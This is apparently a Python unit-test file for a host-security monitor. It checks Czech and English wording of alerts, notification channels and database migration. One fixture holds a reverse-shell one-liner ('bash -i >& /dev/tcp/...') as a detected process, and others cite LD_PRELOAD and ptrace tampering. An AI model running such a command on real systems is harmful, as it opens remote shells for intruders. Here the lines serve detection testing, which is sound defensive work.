"""Readable finding texts (CS/EN), the Maintenance category, notifications in the recipient's language."""
import unittest
from unittest import mock

from sentinel import finding_text as nt, user_notify, utils


class Texts(unittest.TestCase):
    def test_agent_english_fragments(self):
        vpn = ("User VPN/tunnel present: ngrok tunnel (process, user=alice, from 10.0.0.5). "
               "Such a path bypasses the firewall and hides the real source of connections.")
        self.assertEqual(nt.text(vpn, "cs"), "Vlastní VPN nebo tunel: ngrok tunel (proces, uživatel alice, "
                         "z 10.0.0.5). Taková cesta obchází firewall a skrývá skutečný zdroj spojení.")
        self.assertIn("user=alice", nt.text(vpn, "en"))
        self.assertEqual(nt.text("No user VPN or tunnel present.", "cs"), "Žádná vlastní VPN ani tunel.")
        root = "🟢 [ACTIVE] pts/0 from 10.1.2.3 (no PTR) (since 2026-12-14 10:00)"
        self.assertIn("(bez PTR)", nt.text(root, "cs"))
        self.assertIn("(no PTR)", nt.text(root, "en"))

    def test_service_and_disk(self):
        m = "Systemd service 'munge.service' shifted to unexpected state: failed."
        self.assertIn("Služba munge.service je ve stavu „failed“", nt.text(m, "cs"))
        self.assertIn("Service munge.service is in state 'failed'", nt.text(m, "en"))
        d = "Storage target '/home' has exceeded warning capacity threshold. Space Used: 85.0%, Inodes Used: 7.8%."
        self.assertEqual(nt.text(d, "cs"), "Disk /home je zaplněný na 85,0 %.")

    def test_process_and_login(self):
        p = "Suspicious process activity detected: reverse-shell pattern in 'bash' (PID 1): bash -i >& /dev/tcp/x/1 0>&1"
        self.assertTrue(nt.text(p, "cs").startswith("Podezřelý proces: reverse-shell"))
        a = ("Repeated failed logins in the last 60m (50-100 attempts), most from 10.0.0.2 (mgmt.example). "
             "Most tried key: SHA256:abc. Most targeted account: root.")
        self.assertEqual(nt.text(a, "cs"),
                         "Neúspěšná přihlášení za 60 min: 50-100, nejvíc z 10.0.0.2 (mgmt.example), klíč SHA256:abc, cílový účet root.")

    def test_root_multiple_sessions(self):
        m = "🟢 [ACTIVE] pts/0 from 10.0.0.4 (since 2026-12-01 08:13) | 🟢 [ACTIVE] pts/1 from 10.0.0.5 (since 2026-12-01 08:14)"
        self.assertEqual(nt.text(m, "cs").count("Root je přihlášený"), 2)

    def test_file_change_from_params(self):
        params = {"files": [{"path": "/home/svc/.ssh/authorized_keys", "added": ["SHA256:xyz (admin@x)"],
                             "removed": [], "changed": [], "mtime": "2026-12-04 17:14 UTC", "logged_in": ["alice"]}]}
        t = nt.text("SSH keys / scheduled jobs changed: ...", "cs", "file_changed", params)
        self.assertIn("přidáno: SHA256:xyz (admin@x)", t)
        self.assertIn("přihlášen: alice", t)
        self.assertIn("Ověřte, že ji udělal správce", t)
        self.assertIn("added: SHA256:xyz", nt.text("x", "en", "file_changed", params))

    def test_unknown_message_unchanged(self):
        self.assertEqual(nt.text("Something completely different.", "cs"), "Something completely different.")


class MaintenanceCategory(unittest.TestCase):
    def test_channels(self):
        self.assertEqual(utils.channel_for_plugin("agent_security_vulnerability_scan"), "maintenance")
        self.assertEqual(utils.channel_for_plugin("agent_ssl_cert_monitor"), "maintenance")
        self.assertEqual(utils.channel_for_plugin("agent_security_suspicious_activity"), "security")
        self.assertEqual(utils.channel_for_plugin("agent_security_root_monitor"), "root")



def _s(**kw):
    return user_notify._normalize(dict({"categories": ["security"]}, **kw))


class MaintenanceNotifications(unittest.TestCase):
    def test_default_digest(self):
        s = _s()
        self.assertFalse(user_notify.wants_incident(s, "admin", "maintenance", "low", "h", plugin="agent_security_reboot_required"))
        self.assertTrue(user_notify.wants_digest(s, "admin", "maintenance", "low", "h", plugin="agent_security_reboot_required"))

    def test_enabled_category_is_sent_immediately(self):
        s = _s(categories=["security", "maintenance"])
        self.assertTrue(user_notify.wants_incident(s, "admin", "maintenance", "low", "h", plugin="x"))
        self.assertFalse(user_notify.wants_digest(s, "admin", "maintenance", "low", "h", plugin="x"))

    def test_severity_and_language(self):
        self.assertEqual(user_notify.derive_severity("maintenance", None, "INFO"), "low")
        self.assertEqual(_s(lang="en")["lang"], "en")
        self.assertEqual(_s(lang="xx")["lang"], "cs")


class NotificationsInLanguage(unittest.TestCase):
    def test_each_recipient_in_own_language(self):
        from sentinel import notifier
        sent = {}
        fn = lambda who: (lambda title, body: sent.setdefault(who, (title, body)) or True)
        with mock.patch.object(user_notify, "recipients", return_value=[("eva", "ha", fn("eva")), ("bob", "ha", fn("bob"))]), \
             mock.patch.object(user_notify, "load_settings", side_effect=lambda u: {"lang": "en" if u == "bob" else "cs"}), \
             mock.patch.object(user_notify, "add_to_digest"), \
             mock.patch.object(notifier, "_send_to_target", side_effect=lambda target, f, t, b, sev: f(t, b)), \
             mock.patch("sentinel.state.get_problem", return_value={}):
            notifier._throttle.clear()
            notifier.notify("K|x", "agent", "node1",
                            "Systemd service 'munge.service' shifted to unexpected state: failed.", severity="medium")
        self.assertIn("Agenti · střední", sent["eva"][1])
        self.assertIn("— node1", sent["eva"][0])
        self.assertIn("Služba munge.service", sent["eva"][1])
        self.assertIn("Agents · medium", sent["bob"][1])
        self.assertIn("Service munge.service", sent["bob"][1])


if __name__ == "__main__":
    unittest.main()


class ChannelMigration(unittest.TestCase):
    def test_old_security_maintenance_records_are_moved(self):
        import os, sqlite3, tempfile, threading
        from sentinel import state
        tmp = tempfile.NamedTemporaryFile(suffix=".db", delete=False); tmp.close()
        orig = state.DB_FILE; state.DB_FILE = tmp.name
        try:
            state._local = threading.local(); state.init_db()
            c = sqlite3.connect(tmp.name)
            for k, ch, p in (("A", "SECURITY", "agent_security_vulnerability_scan"), ("B", "security", "agent_security_reboot_required"),
                             ("C", "SECURITY", "agent_security_suspicious_activity")):
                c.execute("INSERT INTO problems (key, channel_type, plugin_name, status) VALUES (?,?,?,'active')", (k, ch, p))
            c.commit(); c.close()
            state.init_db()
            c = sqlite3.connect(tmp.name)
            self.assertEqual(dict(c.execute("SELECT key, channel_type FROM problems").fetchall()),
                             {"A": "MAINTENANCE", "B": "MAINTENANCE", "C": "SECURITY"})
            c.close()
        finally:
            state.DB_FILE = orig; os.unlink(tmp.name)


class AgentCycleTime(unittest.TestCase):
    def test_text_and_name(self):
        from sentinel import finding_text as n
        m = ("Agent check cycle is slower than the limit (150 s); slowest checks: check_a, check_b. "
             "Last cycle 427 s: check_a 380 s, check_b 30 s.")
        self.assertIn("naposledy 427 s", n.text(m, "cs"))
        self.assertIn("nejpomalejší: check_a, check_b", n.text(m, "cs"))
        self.assertEqual(n.detector_name("agent_cycle_monitor", "en"), "Agent cycle time")


class ReportRevision(unittest.TestCase):
    """Messages from the 2026-12-05 revision: each has a readable Czech sentence."""
    EXAMPLES = {
        "connect to address 10.0.0.5 and port 22: Connection refused": "odmítá spojení",
        "NFS CRITICAL: 0 of 1 mandatory mounts available": "NFS svazků",
        "cn036 drain$ Epilog error": "Slurmu ve stavu drain",
        "HTTP CRITICAL - Invalid HTTP response received from host on port 443: HTTP/1.1 502 Bad Gateway": "chybu 502",
        "Security: Port list changed on host1. Added: 8000,8090": "otevřely nové síťové porty",
        "Systemd service failed: x.service on host1": "selhala služba x.service",
        "Local disk capacity warning on /: 89% used.": "zaplněný na 89 %",
        "System reboot required.": "restart systému",
        "NEW host 192.0.2.9 (192.0.2.9) ports=none": "porty: žádné",
        "Filesystem(s) remounted READ-ONLY (likely failing SD card / disk): /": "jen pro čtení",
        "Systemd subsystem alert! Failed units detected: a.service": "systemctl status a.service",
        "Drive '/dev/sda' reports failing sectors: 2 pending sectors. Back up and replace": "čekajících sektorů",
    }

    def test_all_translated(self):
        from sentinel import finding_text as n
        for message, part in self.EXAMPLES.items():
            with self.subTest(message):
                self.assertIn(part, n.text(message, "cs"))

    def test_telemetry_from_structure_and_from_key(self):
        from sentinel import finding_text as n
        p = {"category": "Hardware", "metric": "temp.host1", "value": 67, "mean": 58.55, "direction": "↑"}
        self.assertEqual(n.text("x", "cs", "telemetry_anomaly", p),
                         "Teplota na host1 je 67 °C, obvykle kolem 58,5 °C — výrazně víc než běžně. "
                         "Jde o neobvyklý průběh, ne o překročení limitu.")
        old = n.text("Telemetry anomálie ↑: host1 = 67.00 (průměr 58.55, σ=2.37)", "cs",
                       key="TELEMETRY_ANOMALY|Hardware|temp.host1")
        self.assertTrue(old.startswith("Teplota na host1 je 67 °C"))
        self.assertEqual(n.metric_info("Hardware", "temp.host1")[0], "host1", "the machine, not the category")


class FailedUnits(unittest.TestCase):
    def test_by_severity(self):
        from sentinel import finding_text as n
        p = {"units": {"high": ["munge.service"], "low": ["dnf-makecache.service"]}}
        self.assertEqual(n.text("x", "cs", "failed_units", p),
                         "Selhané jednotky systemd — vysoké: munge.service; nízké: dnf-makecache.service. "
                         "Příčinu ukáže: systemctl status munge.service")
        self.assertTrue(n.text("x", "en", "failed_units", p).startswith("Failed systemd units — high: munge.service"))


class TestAgentSelfProtect(unittest.TestCase):
    """Findings of the agent's self-protection checks read well in both languages."""
    CASES = [
        ("agent_self_integrity", "Files of the agent package were changed outside the package manager (1): /opt/sentinel-agent/a.py. Reinstall the package and look for the cause.", "/opt/sentinel-agent/a.py"),
        ("agent_self_config", "The agent configuration changed at 2026-12-16 14:50 (keys: checks.x). Check that the change was made by you or your automation; values are not reported.", "checks.x"),
        ("agent_self_config", "The agent configuration /etc/sentinel/agent_config.yaml has mode 0644: it holds the token and must not be readable by other users (chmod 600).", "0644"),
        ("agent_self_unit", "The agent's systemd unit has lost protection or was changed: RefuseManualStop is off.", "RefuseManualStop"),
        ("agent_self_restart", "The agent that started at 2026-12-16 14:50 did not stop cleanly (crash, SIGKILL, watchdog or power loss). If it repeats, something is killing the agent.", "2026-12-16 14:50"),
        ("agent_self_restart", "The agent was stopped and started again by hand at 2026-12-17 20:05 (no package manager was running). Logged in at that moment: root pts/0 (192.0.2.5).", "root pts/0 (192.0.2.5)"),
        ("agent_self_restart", "The agent was restarted by a package update at 2026-12-17 20:05 (version 2026.12.063 to 2026.12.064).", "2026.12.064"),
        ("agent_self_restart", "The agent was restarted by a package manager at 2026-12-17 20:05 (version 2026.12.064).", "2026.12.064"),
    ]

    def test_czech_text_differs_and_keeps_the_details(self):
        for plugin, msg, detail in self.CASES:
            cs = nt.text(msg, "cs", plugin=plugin)
            self.assertNotEqual(cs, msg, plugin)
            self.assertIn(detail, cs)

    def test_czech_has_no_english_fragments_of_the_unit_check(self):
        msg = "The agent's systemd unit has lost protection or was changed: the unit is not the packaged one (/etc/x.service); RefuseManualStop is off; the watchdog is off; drop-in: /etc/y.conf."
        cs = nt.text(msg, "cs", plugin="agent_self_unit")
        for en in ("the unit is not", "is off", "the watchdog", "drop-in: /"):
            self.assertNotIn(en, cs)
        self.assertEqual(nt.text(msg, "en", plugin="agent_self_unit"), msg)


class TestAgentProtocolTexts(unittest.TestCase):
    CASES = [
        ("agent_reaction_pending", "Agent proposes 2 reaction(s) waiting for approval: ai_processes (bob); persistence:cron.", "ai_processes (bob)"),
        ("agent_response_approved", "Approved reaction was carried out (ai_processes).", "ai_processes"),
        ("agent_response_approved", "Approved reaction was not carried out (ai_processes): the approval came too late (older than 24 h), nothing was run.", "too late"),
        ("agent_self_admin", "A remote session comes from 192.0.2.10, 198.51.100.7, which nothing protects from the ban of failed logins. Add its network to checks.security.auto_response.protected_networks, otherwise a mistyped password can lock you out.", "192.0.2.10"),
        ("agent_service_restarts", "Services restarted by systemd 5 or more times: cron.service, worker.service", "worker.service"),
        ("agent_backup_repos", "Backup is stale or missing in 2 repository(ies): old: last run 2026-12-01 03:00; gone: no backup run found", "gone"),
        ("agent_containers", "Containers with excessive privileges: ci (privileged); mgr (container socket)", "mgr (container socket)"),
        ("agent_clock", "The clock of this machine is about 67 minutes ahead of Sentinel's time. The agent signs with the corrected time, but the machine's own time is wrong: check NTP.", "67"),
        ("agent_clock", "The clock of this machine is about 5 minutes behind Sentinel's time. The agent signs with the corrected time, but the machine's own time is wrong: check NTP.", "5"),
        ("sentinel_alert_backup", "The last Alert backup cannot be restored: alerts-20260101-000000.db: database has no tables", "database has no tables"),
        ("sentinel_alert_geoip_db", "GeoLite2 database missing or older than 60 days: asn, city", "asn, city"),
        ("agent_upgrade", "Agent updated from 2026.12.069 to 2026.12.070: the first cycle ran 64 checks, 1 failed: check_x", "check_x"),
        ("agent_upgrade", "Agent updated from 2026.12.069 to 2026.12.070: the first cycle ran 64 checks, 0 failed", "2026.12.070"),
        ("agent_event_loss", "The agent could not reach the server and dropped 7 event(s) (the offline buffer holds only 500); last loss at 2026-12-17 09:30. Evidence from that period is missing.", "7"),
    ]

    def test_both_languages_and_details_kept(self):
        for plugin, msg, detail in self.CASES:
            cs, en = nt.text(msg, "cs", plugin=plugin), nt.text(msg, "en", plugin=plugin)
            self.assertNotEqual(cs, msg, msg)
            self.assertNotEqual(cs, en)
            self.assertIn(detail, cs)
            self.assertIn(detail, en)


class TestAgentHardeningTexts(unittest.TestCase):
    CASES = [
        ("agent_check_breaker", "Checks paused after repeatedly failing or running too slow: check_a, check_b. The other checks carry on; they run again after the pause.", "check_b"),
        ("agent_audit_log", "The local record of the agent's reactions (/var/lib/sentinel/reactions.log) was tampered with or damaged: line 3 does not follow the previous one (a line was changed, removed or inserted).", "line 3"),
        ("agent_self_tamper", "The agent is being traced (ptrace) by PID 77 (gdb): somebody is reading or changing its memory.", "gdb"),
        ("agent_self_tamper", "Executable code from a writable or deleted location is mapped into the agent: /tmp/libevil.so.", "/tmp/libevil.so"),
        ("agent_self_tamper", "The agent was started with LD_PRELOAD=/tmp/hook.so.", "/tmp/hook.so"),
        ("agent_self_tamper", "The agent configuration, which holds the token, was read by another program: /usr/bin/cat (login uid 1000). If that was not you or your automation, treat the token as stolen and rotate it.", "/usr/bin/cat"),
        ("agent_log_integrity", "Log files that record logins were truncated or removed (covering tracks?): /var/log/wtmp truncated.", "wtmp"),
        ("agent_log_integrity", "A logging service that was running is stopped or disabled: auditd.", "auditd"),
    ]

    def test_both_languages_and_details_kept(self):
        for plugin, msg, detail in self.CASES:
            cs, en = nt.text(msg, "cs", plugin=plugin), nt.text(msg, "en", plugin=plugin)
            self.assertNotEqual(cs, msg, msg)
            self.assertNotEqual(cs, en, msg)
            self.assertIn(detail, cs)
            self.assertIn(detail, en)
            self.assertNotIn("ptrace)", cs.replace("přes ptrace", ""))
